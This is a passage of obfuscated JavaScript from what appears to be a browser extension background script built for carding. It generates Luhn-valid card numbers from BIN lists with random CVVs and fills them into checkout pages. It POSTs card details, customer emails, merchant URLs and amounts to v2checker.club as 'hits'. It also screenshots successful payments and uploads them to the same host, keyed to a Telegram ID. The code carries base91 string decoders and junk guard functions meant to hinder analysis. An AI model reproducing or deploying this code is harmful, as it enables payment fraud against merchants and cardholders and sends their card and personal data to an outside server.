                throw Error("Invalid continuation byte");
              }
            }
            /* 248 => numeric constant used in the surrounding arithmetic (if ((callArgumentOther & 248) == 240) { computedNumberExtra = helper_4(); computedNumberSe) */
            if ((callArgumentOther & 248) == 240) {
              computedNumberExtra = helper_4();
              computedNumberSecond = helper_4();
              computedNumberThird = helper_4();
              computedNumberFourth =
                ((callArgumentOther & 7) << 18) |
                (computedNumberExtra << 12) |
                (computedNumberSecond << 6) |
                computedNumberThird;
              /* 1114111 => max Unicode code point (0x10FFFF) */
              if (computedNumberFourth >= 65536 && computedNumberFourth <= 0x10ffff) {
                return computedNumberFourth;
              }
            }
            throw Error("Invalid UTF-8 detected");
          }
          computedNumberAlt = void 0x0;
          computedNumberNext = void 0x0;
          computedNumberVariant = void 0x0;
          /*
           * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
           */
          function getDecodedString(decodeFn) {
            var emptyListNext, computedNumberExtra;
            computedNumberAlt = callbackFnBackup(decodeFn);
            computedNumberNext = computedNumberAlt.length;
            computedNumberVariant = 0;
            emptyListNext = [];
            computedNumberExtra = void 0x0;
            while ((computedNumberExtra = callbackFnMore()) !== false) emptyListNext.push(computedNumberExtra);
            return helper(emptyListNext);
          }
          buildVersionEncode.version = "3.0.0";
          buildVersionEncode.encode = helper_3;
          buildVersionEncode.decode = getDecodedString;
        }
      )(typeof exports === "undefined" ? (this.utf8 = {}) : exports);
    };
  }
  if ("RPe1OFJ" in helper) {
    callback();
  }
  return new Promise(
    /*
     * SUMMARY: Sends messages to the extension runtime, then reads and writes extension storage and schedules delayed work and inspects browser tabs. Takes 2 arguments (callback, callback_2). Returns computed values.
     */
    (callback, callback_2) => {
      if (!callArgumentFifth) {
        console.error("Background: Invalid tab ID for screenshot");
        callback_2(new Error("Invalid tab ID for screenshot"));
        return;
      }
      chrome.storage.local.get(
        ["screenshotNameFormat", "sendScreenshotsToTelegram", "telegramId", "blurEmailInScreenshots"],
        /*
         * SUMMARY: Sends messages to the extension runtime, then schedules delayed work and inspects browser tabs and notifies external webhook endpoints. Takes one argument (buildBlurEmailInScreenshotsSendScreenshotsToTelegram). Returns computed values.
         */
        (buildBlurEmailInScreenshotsSendScreenshotsToTelegram) => {
          chrome.tabs.get(
            callArgumentFifth,
            /*
             * SUMMARY: Sends messages to the extension runtime, then schedules delayed work and inspects browser tabs and notifies external webhook endpoints. Takes one argument (buildUrlWindowId). Returns computed values.
             */
            (buildUrlWindowId) => {
              if (chrome.runtime.lastError) {
                callback_2(new Error("Error getting tab: " + chrome.runtime.lastError.message));
                return;
              }
              if (!buildUrlWindowId) {
                callback_2(new Error("Tab not found"));
                return;
              }
              if (
                !buildUrlWindowId.url ||
                (!buildUrlWindowId.url.startsWith("http://") && !buildUrlWindowId.url.startsWith("https://"))
              ) {
                if ("JXWA93" in helper) {
                  callbackFnBackup();
                }
                /*
                 * SUMMARY: Handles asynchronous work. Returns a result.
                 */
                function callbackFnBackup() {
                  /*
                   * SUMMARY: Handles asynchronous work. Takes one argument (destructured). Returns a result.
                   */
                  module.exports = async (
                    callbackFnAgain = () => {
                      throw new Error("No redacted path provided");
                    },
                  ) => {
                    const set = new Set(process.argv.slice(2));
                    if (!set.has("--version")) {
                      if (set.size !== 1) return false;
                      if (!set.has("-v")) return false;
                    }
                    await (
                      /*
                       * SUMMARY: Runs a block of module logic. Takes 2 arguments (callArgumentOther, arg_2_13). Returns a result.
                       */
                      async (callArgumentOther, arg_2_13) => {
                        if (callArgumentOther) return " (standalone)";
                        if (arg_2_13 === (await callbackFnAgain())) return " (local)";
                        return "";
                      }
                    )();
                    return true;
                  };
                }
                callback_2(new Error("Invalid URL for screenshot"));
                return;
              }
              chrome.tabs.update(
                callArgumentFifth,
                {
                  ["active"]: true,
                },
                /*
                 * SUMMARY: Sends messages to the extension runtime, then schedules delayed work and inspects browser tabs and notifies external webhook endpoints. Returns computed values.
                 */
                () => {
                  if (chrome.runtime.lastError) {
                    callback_2(new Error("Error activating tab: " + chrome.runtime.lastError.message));
                    return;
                  }
                  chrome.windows.update(
                    buildUrlWindowId.windowId,
                    {
                      ["focused"]: true,
                    },
                    /*
                     * SUMMARY: Sends messages to the extension runtime, then schedules delayed work and inspects browser tabs and notifies external webhook endpoints. Returns computed values.
                     */
                    () => {
                      if (chrome.runtime.lastError) {
                        /*
                         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
                         */
                        function callbackFnBackup(callArgumentOther) {
                          var base91Alphabet =
                              '(/|?@u{38vmPK*_drQtHJeN+DoM<B#!^%=FR}aXCG[6.5cw4fnjA"&hlTLSqxpy]bI09;,sZ7U1:EY`Oi$2V)Wzk~g>',
                            encodedText,
                            encodedLength,
                            outputBytes,
                            callArgumentBackup,
                            loopCounterNext,
                            lastValue,
                            charIndex;
                          encodedText = "" + (callArgumentOther || "");
                          encodedLength = encodedText.length;
                          outputBytes = [];
                          callArgumentBackup = 0;
                          loopCounterNext = 0;
                          lastValue = -1;
                          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                            if (indexofMap === -1) continue;
                            if (lastValue < 0) {
                              lastValue = indexofMap;
                            } else {
                              lastValue += indexofMap * 91;
                              callArgumentBackup |= lastValue << loopCounterNext;
                              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                              do {
                                outputBytes.push(callArgumentBackup & 255);
                                callArgumentBackup >>= 8;
                                loopCounterNext -= 8;
                              } while (loopCounterNext > 7);
                              lastValue = -1;
                            }
                          }
                          if (lastValue > -1) {
                            outputBytes.push((callArgumentBackup | (lastValue << loopCounterNext)) & 255);
                          }
                          return callbackFnNext(outputBytes);
                        }
                        /*
                         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                         */
                        function getDecodedString(decodeFn) {
                          if (typeof decodedStringCache[decodeFn] === "undefined") {
                            return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
                          }
                          return decodedStringCache[decodeFn];
                        }
                        callback_2(new Error("Error focusing window: " + chrome.runtime.lastError.message));
                        return;
                      }
                      const bluremailinscreenshotsMap =
                          buildBlurEmailInScreenshotsSendScreenshotsToTelegram.blurEmailInScreenshots || false,
                        promise = new Promise(
                          /*
                           * SUMMARY: Sends messages to the extension runtime, then schedules delayed work and inspects browser tabs. Takes one argument (callback).
                           */
                          (callback) => {
                            bluremailinscreenshotsMap
                              ? chrome.tabs.sendMessage(
                                  callArgumentFifth,
                                  {
                                    ["type"]: "PREPARE_FOR_SCREENSHOT",
                                    ["blurEmail"]: true,
                                  },
                                  /*
                                   * SUMMARY: Schedules delayed work. Takes one argument (callArgumentOther).
                                   */
                                  (callArgumentOther) => {
                                    if (chrome.runtime.lastError) {
                                      console.warn("Could not blur emails:", chrome.runtime.lastError.message);
                                    }
                                    /* 100 => delay in milliseconds */
                                    setTimeout(callback, 100);
                                  },
                                )
                              : callback();
                          },
                        );
                      promise.then(
                        /*
                         * SUMMARY: Sends messages to the extension runtime, then schedules delayed work and inspects browser tabs and notifies external webhook endpoints. Returns computed values.
                         */
                        () => {
                          /* 500 => delay in milliseconds */
                          setTimeout(
                            /*
                             * SUMMARY: Sends messages to the extension runtime, then schedules delayed work and inspects browser tabs and notifies external webhook endpoints. Returns computed values.
                             */
                            () => {
                              let loopCounterNext = 0;
                              const loopCounterVariant = 3,
                                sendTabMessageFormat =
                                  /*
                                   * SUMMARY: Sends messages to the extension runtime, then schedules delayed work and inspects browser tabs and notifies external webhook endpoints. Returns computed values.
                                   */
                                  () => {
                                    loopCounterNext++;
                                    chrome.tabs.captureVisibleTab(
                                      buildUrlWindowId.windowId,
                                      {
                                        ["format"]: "png",
                                        ["quality"]: 100,
                                      },
                                      /*
                                       * SUMMARY: Sends messages to the extension runtime, then schedules delayed work and inspects browser tabs and notifies external webhook endpoints. Takes one argument (callArgumentOther). Returns computed values.
                                       */
                                      (callArgumentOther) => {
                                        /*
                                         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
                                         */
                                        function callbackFnBackup(callArgumentBackup) {
                                          var base91Alphabet =
                                              '[bHUWns7pCGwf1oq<gD(#R^4jdiJc&y3PYQamT9OF5*!$l:L2E+SX);hkBM,Zzt~`e.u"}>Nv%|_=]Ir@?{/08Kx6VA',
                                            encodedText,
                                            encodedLength,
                                            outputBytes,
                                            callArgumentAgain,
                                            loopCounterSecond,
                                            lastValue,
                                            charIndex;
                                          encodedText = "" + (callArgumentBackup || "");
                                          encodedLength = encodedText.length;
                                          outputBytes = [];
                                          callArgumentAgain = 0;
                                          loopCounterSecond = 0;
                                          lastValue = -1;
                                          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                                            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                                            if (indexofMap === -1) continue;
                                            if (lastValue < 0) {
                                              lastValue = indexofMap;
                                            } else {
                                              lastValue += indexofMap * 91;
                                              callArgumentAgain |= lastValue << loopCounterSecond;
                                              loopCounterSecond += (lastValue & 8191) > 88 ? 13 : 14;
                                              do {
                                                outputBytes.push(callArgumentAgain & 255);
                                                callArgumentAgain >>= 8;
                                                loopCounterSecond -= 8;
                                              } while (loopCounterSecond > 7);
                                              lastValue = -1;
                                            }
                                          }
                                          if (lastValue > -1) {
                                            outputBytes.push(
                                              (callArgumentAgain | (lastValue << loopCounterSecond)) & 255,
                                            );
                                          }
                                          return callbackFnNext(outputBytes);
                                        }
                                        /*
                                         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                                         */
                                        function getDecodedString(decodeFn) {
                                          if (typeof decodedStringCache[decodeFn] === "undefined") {
                                            return (decodedStringCache[decodeFn] = callbackFnBackup(
                                              stringList[decodeFn],
                                            ));
                                          }
                                          return decodedStringCache[decodeFn];
                                        }
                                        if (bluremailinscreenshotsMap) {
                                          chrome.tabs.sendMessage(callArgumentFifth, {
                                            ["type"]: "RESTORE_EMAILS",
                                          });
                                        }
                                        if (chrome.runtime.lastError) {
                                          console.error(
                                            "Capture attempt " + loopCounterNext + " failed:",
                                            chrome.runtime.lastError,
                                          );
                                          if (loopCounterNext < loopCounterVariant) {
                                            setTimeout(sendTabMessageFormat, 1000);
                                            return;
                                          }
                                          callback_2(
                                            new Error(
                                              "Error capturing screenshot: " + chrome.runtime.lastError.message,
                                            ),
                                          );
                                          return;
                                        }
                                        if (!callArgumentOther) {
                                          if (loopCounterNext < loopCounterVariant) {
                                            setTimeout(sendTabMessageFormat, 1000);
                                            return;
                                          }
                                          callback_2(new Error("No screenshot data received"));
                                          return;
                                        }
                                        if (
                                          buildBlurEmailInScreenshotsSendScreenshotsToTelegram.sendScreenshotsToTelegram &&
                                          buildBlurEmailInScreenshotsSendScreenshotsToTelegram.telegramId
                                        ) {
                                          buildErrorStartsWith(
                                            callArgumentOther,
                                            buildBlurEmailInScreenshotsSendScreenshotsToTelegram.telegramId,
                                          );
                                        }
                                        const loopCounterExtra = new Date()
                                          .toISOString()
                                          .replace(new RegExp("[:.]", "g"), "-");
                                        let joinedText;
                                        if (buildBlurEmailInScreenshotsSendScreenshotsToTelegram.screenshotNameFormat) {
                                          joinedText =
                                            buildBlurEmailInScreenshotsSendScreenshotsToTelegram.screenshotNameFormat.replace(
                                              "{timestamp}",
                                              loopCounterExtra,
                                            );
                                          if (!joinedText.endsWith(".png")) {
                                            joinedText += ".png";
                                          }
                                        } else {
                                          joinedText = "payment_success_" + loopCounterExtra + ".png";
                                        }
                                        chrome.downloads.download(
                                          {
                                            ["url"]: callArgumentOther,
                                            ["filename"]: joinedText,
                                            ["saveAs"]: false,
                                          },
                                          /*
                                           * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
                                           */
                                          (callArgumentBackup) => {
                                            /*
                                             * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
                                             */
                                            function callbackFnAgain(callArgumentAgain) {
                                              var base91Alphabet =
                                                  '|^LJ:wtbaQMV6T0%?<k)[1#xA5o(g9zuNqD7eR@m*OKF+"/yI~`c=]lrp>WBYdP;hCHEviS.j4${}n!,3&sZU8_Gf2X',
                                                encodedText,
                                                encodedLength,
                                                outputBytes,
                                                callArgumentMore,
                                                loopCounterSecond,
                                                lastValue,
                                                charIndex;
                                              encodedText = "" + (callArgumentAgain || "");
                                              encodedLength = encodedText.length;
                                              outputBytes = [];
                                              callArgumentMore = 0;
                                              loopCounterSecond = 0;
                                              lastValue = -1;
                                              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                                                var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                                                if (indexofMap === -1) continue;
                                                if (lastValue < 0) {
                                                  lastValue = indexofMap;
                                                } else {
                                                  lastValue += indexofMap * 91;
                                                  callArgumentMore |= lastValue << loopCounterSecond;
                                                  loopCounterSecond += (lastValue & 8191) > 88 ? 13 : 14;
                                                  do {
                                                    outputBytes.push(callArgumentMore & 255);
                                                    callArgumentMore >>= 8;
                                                    loopCounterSecond -= 8;
                                                  } while (loopCounterSecond > 7);
                                                  lastValue = -1;
                                                }
                                              }
                                              if (lastValue > -1) {
                                                outputBytes.push(
                                                  (callArgumentMore | (lastValue << loopCounterSecond)) & 255,
                                                );
                                              }
                                              return callbackFnNext(outputBytes);
                                            }
                                            /*
                                             * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                                             */
                                            function getDecodedString(decodeFn) {
                                              if (typeof decodedStringCache[decodeFn] === "undefined") {
                                                return (decodedStringCache[decodeFn] = callbackFnAgain(
                                                  stringList[decodeFn],
                                                ));
                                              }
                                              return decodedStringCache[decodeFn];
                                            }
                                            if (chrome.runtime.lastError) {
                                              callback_2(
                                                new Error(
                                                  "Error saving screenshot: " + chrome.runtime.lastError.message,
                                                ),
                                              );
                                              return;
                                            }
                                            callback();
                                          },
                                        );
                                      },
                                    );
                                  };
                              sendTabMessageFormat();
                            },
                            500,
                          );
                        },
                      );
                    },
                  );
                },
              );
            },
          );
        },
      );
    },
  );
}
// ── function: data: "Background: Cannot send ", "data:image" ──
/*
 * SUMMARY: Issues HTTP requests, then serializes values to JSON and notifies external webhook endpoints. Takes 2 arguments (startswith, arg_2_14). Returns a result.
 */
function buildErrorStartsWith(startswith, arg_2_14) {
  if (!arg_2_14) {
    console.error("Background: Cannot send screenshot - telegramId is not set");
    return;
  }
  if (!startswith || !startswith.startsWith("data:image")) {
    console.error("Background: Invalid screenshot data URL format");
    return;
  }
  fetch("https://v2checker.club/service2/api/screenshot", {
    ["method"]: "POST",
    ["headers"]: {
      ["Content-Type"]: "application/json",
    },
    ["body"]: JSON.stringify({
      ["telegramId"]: arg_2_14,
      ["screenshot"]: startswith,
    }),
  })
    .then((json) => {
      return json.json();
    })
    .then(
      /*
       * SUMMARY: Notifies external webhook endpoints. Takes one argument (buildStatusError).
       */
      (buildStatusError) => {
        buildStatusError.status === "Screenshot sent"
          ? 0x0
          : console.error(
              "Background: Failed to send screenshot to Telegram:",
              buildStatusError.error || "Unknown error",
            );
      },
    )
    .catch((callArgumentFifth) => {
      console.error("Background: Error sending screenshot to Telegram:", callArgumentFifth);
    });
}
// ── function: chrome.storage.local.get, chrome.storage.local, chrome.storage ──
/*
 * SUMMARY: Issues HTTP requests, then reads and writes extension storage and serializes values to JSON and notifies external webhook endpoints. Takes 2 arguments (callArgumentFifth, buildAmountDueCurrency). Returns computed values.
 */
function issueHttpRequestNext(callArgumentFifth, buildAmountDueCurrency) {
  if (!keywordTagAlt || !callArgumentNext) {
    console.error("Background: Cannot send hit - telegramId or linked status is not set");
    return;
  }
  chrome.storage.local.get(
    ["telegramNotifications"],
    /*
     * SUMMARY: Issues HTTP requests, then serializes values to JSON and notifies external webhook endpoints. Takes one argument (telegramnotifications). Returns computed values.
     */
    (telegramnotifications) => {
      if (telegramnotifications.telegramNotifications !== false) {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
         */
        function callbackFnBackup(callArgumentOther) {
          var base91Alphabet =
              'ZIG2~DuFXsvC$W1PLw.Q"`8yM_qROkc5<e^Kt|p9(H!baz)n7:YmB]UA3%d0g#Jh*i>f&j?{6SVrxNT,l}+@o4;=[/E',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentBackup,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentOther || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentBackup = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentBackup |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentBackup & 255);
                callArgumentBackup >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentBackup | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        }
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
         */
        function getDecodedString(decodeFn) {
          if (typeof decodedStringCache[decodeFn] === "undefined") {
            return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
          }
          return decodedStringCache[decodeFn];
        }
        let toFixedValue,
          amountdueMap = Number(buildAmountDueCurrency.amountDue);
        !isNaN(amountdueMap) ? (toFixedValue = (amountdueMap / 100).toFixed(2)) : (toFixedValue = "N/A");
        let currencyMap = buildAmountDueCurrency.currency || "USD",
          businessurlMap = buildAmountDueCurrency.businessUrl ? buildAmountDueCurrency.businessUrl : "N/A",
          customeremailMap = buildAmountDueCurrency.customerEmail
            ? buildAmountDueCurrency.customerEmail
            : "Email not provided",
          successurlMap = buildAmountDueCurrency.successUrl ? buildAmountDueCurrency.successUrl : "N/A";
        const joinedText =
            "" +
            callArgumentFifth.number +
            "|" +
            callArgumentFifth.month +
            "|" +
            callArgumentFifth.year +
            "|" +
            callArgumentFifth.cvv,
          telegramid = {
            ["telegramId"]: keywordTagAlt,
            ["cardDetails"]: joinedText,
            ["successUrl"]: successurlMap,
            ["businessUrl"]: businessurlMap,
            ["customerEmail"]: customeremailMap,
            ["amountDue"]: toFixedValue,
            ["currency"]: currencyMap,
          };
        fetch("https://v2checker.club/service2/api/hit", {
          ["method"]: "POST",
          ["headers"]: {
            ["Content-Type"]: "application/json",
          },
          ["body"]: JSON.stringify(telegramid),
        })
          .then((json) => {
            return json.json();
          })
          .then(
            /*
             * SUMMARY: Notifies external webhook endpoints. Takes one argument (buildStatusError). Returns computed values.
             */
            (buildStatusError) => {
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
               */
              function fulfilledHandler(callArgumentOther) {
                var base91Alphabet =
                    '=_eKu3O^R/<dZta&6E]ipoQ@>HIky:B2J8%?74D.VPW}z);FC[N,(vSmsA9T+~h!fqw$c|x*XrlL1nbgU"5#G0MY{`j',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  callArgumentBackup,
                  loopCounterNext,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgumentOther || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                callArgumentBackup = 0;
                loopCounterNext = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (indexofMap === -1) continue;
                  if (lastValue < 0) {
                    lastValue = indexofMap;
                  } else {
                    lastValue += indexofMap * 91;
                    callArgumentBackup |= lastValue << loopCounterNext;
                    loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(callArgumentBackup & 255);
                      callArgumentBackup >>= 8;
                      loopCounterNext -= 8;
                    } while (loopCounterNext > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((callArgumentBackup | (lastValue << loopCounterNext)) & 255);
                }
                return callbackFnNext(outputBytes);
              }
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
               */
              function getDecodedString(decodeFn) {
                if (typeof decodedStringCache[decodeFn] === "undefined") {
                  return (decodedStringCache[decodeFn] = fulfilledHandler(stringList[decodeFn]));
                }
                return decodedStringCache[decodeFn];
              }
              if ("uMnvD3" in helper) {
                buildTruncRound();
              }
              /*
               * SUMMARY: Runs a block of module logic. Returns computed values.
               */
              function buildTruncRound() {
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
                 */
                function helper(callArgumentOther) {
                  /* 67108864 => large offset constant used by the obfuscated arithmetic */
                  /* 33554432 => large offset constant used by the obfuscated arithmetic */
                  return (
                    callArgumentOther[1] * 67108864 +
                    (callArgumentOther[0] < 0 ? 33554432 | callArgumentOther[0] : callArgumentOther[0])
                  );
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (loopCounterNext). Returns computed values.
                 */
                function buildTruncRound(loopCounterNext) {
                  switch (((loopCounterNext & 33554432) !== 0) * 1 + (loopCounterNext < 0) * 2) {
                    case 0:
                      return [loopCounterNext % 33554432, Math.trunc(loopCounterNext / 67108864)];
                    case 1:
                      return [(loopCounterNext % 33554432) - 33554432, Math.trunc(loopCounterNext / 67108864) + 1];
                    case 2:
                      return [
                        (((loopCounterNext + 33554432) % 33554432) + 33554432) % 33554432,
                        Math.round(loopCounterNext / 67108864),
                      ];
                    case 3:
                      return [loopCounterNext % 33554432, Math.trunc(loopCounterNext / 67108864)];
                  }
                }
                let helperResult = helper([2, 4]),
                  helperResultAlt = helper([1, 2]),
                  joinedTextAlt = helperResult + helperResultAlt,
                  computedNumberAlt = joinedTextAlt - helperResultAlt,
                  computedNumberNext = computedNumberAlt * 2,
                  computedNumberVariant = computedNumberNext / 2;
                console.log(buildTruncRound(joinedTextAlt));
                console.log(buildTruncRound(computedNumberAlt));
                console.log(buildTruncRound(computedNumberNext));
                console.log(buildTruncRound(computedNumberVariant));
              }
              if (buildStatusError.status === "V2 hit sent") {
              } else {
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
                 */
                function fulfilledHandlerAlt(callArgumentOther) {
                  var base91Alphabet =
                      'Q%fAB=&G,N![eV6pS$.WJ(8:;YMIXC"k_@3x<jrn]5a1DZul*vw^)}b2{d~>y`0ztEHT/iKoRU#7L?Pm49OgF|qhsc+',
                    encodedText,
                    encodedLength,
                    outputBytes,
                    callArgumentBackup,
                    loopCounterNext,
                    lastValue,
                    charIndex;
                  encodedText = "" + (callArgumentOther || "");
                  encodedLength = encodedText.length;
                  outputBytes = [];
                  callArgumentBackup = 0;
                  loopCounterNext = 0;
                  lastValue = -1;
                  for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                    var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                    if (indexofMap === -1) continue;
                    if (lastValue < 0) {
                      lastValue = indexofMap;
                    } else {
                      lastValue += indexofMap * 91;
                      callArgumentBackup |= lastValue << loopCounterNext;
                      loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                      do {
                        outputBytes.push(callArgumentBackup & 255);
                        callArgumentBackup >>= 8;
                        loopCounterNext -= 8;
                      } while (loopCounterNext > 7);
                      lastValue = -1;
                    }
                  }
                  if (lastValue > -1) {
                    outputBytes.push((callArgumentBackup | (lastValue << loopCounterNext)) & 255);
                  }
                  return callbackFnNext(outputBytes);
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                 */
                function getDecodedString(decodeFn) {
                  if (typeof decodedStringCache[decodeFn] === "undefined") {
                    return (decodedStringCache[decodeFn] = fulfilledHandlerAlt(stringList[decodeFn]));
                  }
                  return decodedStringCache[decodeFn];
                }
                console.error("Background: Failed to send hit to Telegram:", buildStatusError.error || "Unknown error");
              }
            },
          )
          .catch((callArgumentOther) => {
            console.error("Background: Error sending card to backend:", callArgumentOther);
          });
      }
    },
  );
}
// ── function: chrome.storage.local.get, chrome.storage.local, chrome.storage ──
/*
 * SUMMARY: Reads and writes extension storage, then builds regular expressions. Takes 3 arguments (callArgumentFifth, tab, callback). Returns a result.
 */
function loadFromLocalStoreCardmode(callArgumentFifth, tab, callback) {
  let tabMap = tab.tab ? tab.tab.id : null;
  if (!tabMap) {
    callback({
      ["card"]: null,
    });
    return true;
  }
  let getMap = map.get(tabMap) || {},
    keywordTagVariant = "";
  if (getMap.paymentInfo && getMap.paymentInfo.businessUrl) {
    keywordTagVariant = getMap.paymentInfo.businessUrl
      .replace(new RegExp("^https?:\\/\\/(www\\.)?", ""), "")
      .replace(new RegExp("\\/$", ""), "")
      .toLowerCase();
  }
  chrome.storage.local.get(
    ["cardMode", "cardList", "bins"],
    /*
     * SUMMARY: Reads and writes extension storage, then builds regular expressions. Takes one argument (buildCardModeCardList). Returns a result.
     */
    (buildCardModeCardList) => {
      const cardmodeMap = buildCardModeCardList.cardMode || "BIN";
      if (cardmodeMap === "CC" && buildCardModeCardList.cardList && buildCardModeCardList.cardList.length > 0) {
        const cardlistMap = sendRuntimeMessageAlt(buildCardModeCardList.cardList);
        if (cardlistMap.status === "success") {
          const cardMap = cardlistMap.card;
          callback({
            ["card"]: cardMap,
          });
        } else {
          callback({
            ["error"]: cardlistMap.message,
          });
        }
        return;
      }
      const callArgumentOther = keywordTagVariant
          .toLowerCase()
          .replace(new RegExp("^https?:\\/\\/(www\\.)?", ""), "")
          .replace(new RegExp("\\/$", ""), ""),
        getMap = mapInstanceAlt.get(callArgumentOther);
      if (!getMap.binChoice) {
        getMap && !getMap.useDefaultBin
          ? ((getMap.binChoice = "temp"), (getMap.tempBin = getMap))
          : (getMap.binChoice = "default");
        map.set(tabMap, getMap);
      }
      if (getMap.useDefaultBin) {
        getMap.binChoice = "default";
        getMap.tempBin = null;
        map.set(tabMap, getMap);
      }
      if (getMap.binChoice === "temp" && getMap.tempBin) {
        const tempbinMap = callbackFnOther(getMap.tempBin);
        if (tempbinMap && tempbinMap.length >= 3) {
          const [tempbinMapAlias, tempbinMapAliasAlt, tempbinMapAliasNext] = tempbinMap,
            gencvvMap = callArgumentFourth.genCVV();
          callback({
            ["card"]: {
              ["number"]: tempbinMapAlias,
              ["month"]: tempbinMapAliasAlt,
              ["year"]: tempbinMapAliasNext,
              ["cvv"]: gencvvMap,
            },
          });
        } else {
          console.error("Background: Failed to generate card from temp bin");
          callback({
            ["error"]: "Failed to generate card from temp bin",
          });
        }
      } else {
        chrome.storage.local.get(
          ["bins"],
          /*
           * SUMMARY: Runs a block of module logic. Takes one argument (bins).
           */
          (bins) => {
            if (bins.bins && bins.bins.length > 0) {
              const binsMap = drawRandomSample(bins.bins),
                builtReplaceToLowerCase = callbackFnOther(binsMap);
              if (builtReplaceToLowerCase && builtReplaceToLowerCase.length >= 3) {
                const [callArgumentBackup, callArgumentAgain, callArgumentMore] = builtReplaceToLowerCase,
                  gencvvMap = callArgumentFourth.genCVV();
                callback({
                  ["card"]: {
                    ["number"]: callArgumentBackup,
                    ["month"]: callArgumentAgain,
                    ["year"]: callArgumentMore,
                    ["cvv"]: gencvvMap,
                  },
                });
              } else {
                console.error("Background: Failed to generate card from default bin");
                callback({
                  ["error"]: "Failed to generate card from default bin",
                });
              }
            } else {
              console.error("Background: No bins available");
              callback({
                ["error"]: "No bins available",
              });
            }
          },
        );
      }
    },
  );
  return true;
}
// ── init block: data: "extra", "genCard" ──
class callArgumentFourth {
  static ["extra"];
  static ["mm"];
  static ["yy"];
  static ["cvv"];
  static ["gen"](callArgumentFifth, callArgumentOther = "", collectedList = "", callArgumentBackup = "") {
    this.extra = callArgumentFifth;
    this.mm = parseInt(callArgumentOther, 10);
    this.yy = parseInt(collectedList.slice(-2), 10);
    this.cvv = callArgumentBackup.replace(new RegExp("\\D", "g"), "");
    const gencardMap = this.genCard();
    return gencardMap;
  }
  static ["genCard"]() {
    return [this.genCC(), this.genMM(), this.genYY()];
  }
  static ["genCC"]() {
    let loopCounterNext = 15;
    if (this.extra.slice(0, 2) === "37") {
      loopCounterNext = 14;
    }
    let extra;
    if (this.extra.length === loopCounterNext + 1) {
      extra = this.extra;
      extra = extra
        .split("")
        .map((callArgumentFifth) => {
          return callArgumentFifth === "x" ? Math.floor(Math.random() * 10) : callArgumentFifth;
        })
        .join("");
      loopCounterNext++;
      return this.genNum(extra, loopCounterNext);
    }
    extra = this.extra.slice(0, loopCounterNext).replace(new RegExp("[^0-9x]", "g"), "");
    extra = extra
      .split("")
      .map((callArgumentFifth) => {
        return callArgumentFifth === "x" ? Math.floor(Math.random() * 10) : callArgumentFifth;
      })
      .join("");
    loopCounterNext++;
    return this.genNum(extra, loopCounterNext);
  }
  static ["genNum"](callArgumentFifth, loopCounterNext) {
    if (callArgumentFifth.length === loopCounterNext) {
      return callArgumentFifth;
    }
    let callArgumentOther = callArgumentFifth;
    while (callArgumentOther.length < loopCounterNext - 1) callArgumentOther += Math.floor(Math.random() * 10);
    let loopCounterVariant = 0,
      loopCounterExtra = 0;
    const callArgumentBackup = callArgumentOther.split("").reverse().join("");
    while (loopCounterExtra < loopCounterNext - 1) {
      let computedNumberAlt = callArgumentBackup[loopCounterExtra] * 2;
      /* 9 => numeric constant used in the surrounding arithmetic (if (computedNumberAlt > 9) { computedNumberAlt -= 9; }) */
      if (computedNumberAlt > 9) {
        computedNumberAlt -= 9;
      }
      loopCounterVariant += computedNumberAlt;
